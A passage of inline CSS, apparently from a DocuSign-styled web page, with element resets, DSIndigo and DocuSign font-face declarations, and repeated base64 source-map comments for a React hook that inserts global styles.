xlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        legend {
            display: table;
            margin: 0;
            padding: 0;
            width: 100%;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        button::-moz-focus-inner {
            border-style: none;
            padding: 0;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        .css-1t2b5fr-XfKEInUXo a:focus,
        .css-1t2b5fr-XfKEInUXo button:focus,
        .css-1t2b5fr-XfKEInUXo input:focus+label {
            outline: none !important;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 400;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Regular.woff2") format("woff2"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Regular.woff") format("woff");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 500;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Medium.woff2") format("woff2"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Medium.woff") format("woff");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 600;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Semibold.woff2") format("woff2"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Semibold.woff") format("woff");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 700;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Bold.woff2") format("woff2"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Bold.woff") format("woff");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "1_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.svg#1_Docusign") format("svg");
        }

